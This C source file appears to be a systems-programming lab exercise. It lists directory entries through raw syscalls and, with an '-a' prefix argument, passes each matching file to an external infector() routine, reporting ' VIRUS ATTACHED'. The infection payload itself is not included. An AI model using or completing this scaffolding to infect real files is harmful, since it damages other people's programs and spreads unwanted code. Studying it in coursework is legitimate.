#include "util.h"

#define SYS_WRITE 4
#define STDOUT 1
#define SYS_OPEN 5
#define O_RDWR 2
#define SYS_SEEK 19
#define SEEK_SET 0
#define SHIRA_OFFSET 0x291
#define SYS_EXIT     1
#define SYS_GETDENTS 141
#define O_RDONLY     0
extern int system_call();
extern int infector(char* filename);
extern void infection(void);   

struct linux_dirent {
    unsigned long  d_ino;
    unsigned long  d_off;
    unsigned short d_reclen;
    char           d_name[];
};

char buf[8192];

int main (int argc , char* argv[], char* envp[])
{
    char *prefix = 0;
    int i;

    for (i = 1; i < argc; i++) {
        if (argv[i][0] == '-' && argv[i][1] == 'a') {
            prefix = argv[i] + 2;
        }
    }

    int fd = system_call(SYS_OPEN, ".", O_RDONLY, 0);
    if (fd < 0)
        system_call(SYS_EXIT, 0x55, 0, 0);
    int nread = system_call(SYS_GETDENTS, fd, buf, 8192);
    system_call(6 , fd, 0, 0);
    if (nread < 0)
        system_call(SYS_EXIT, 0x55, 0, 0);

    int bpos = 0;

while (bpos < nread) {
    struct linux_dirent *d =
        (struct linux_dirent *)(buf + bpos);

    char *name = d->d_name;

    int match = (!prefix) ||
                (strncmp(name, prefix, strlen(prefix)) == 0);

    if (match) {
        system_call(SYS_WRITE, STDOUT, name, strlen(name));

        if (prefix) {
            int rc = infector(name);
            if (rc > 0)
                system_call(SYS_WRITE, STDOUT, "GGG", 3);
            if (rc >= 0) {
                system_call(SYS_WRITE, STDOUT, " VIRUS ATTACHED\n", 16);
            } else {
                system_call(SYS_WRITE, STDOUT, " ERROR\n", 7);
                system_call(SYS_EXIT, 0x55, 0, 0);
            }
        } else {
            system_call(SYS_WRITE, STDOUT, "\n", 1);
        }
    }

    bpos += d->d_reclen;
}


  return 0;
}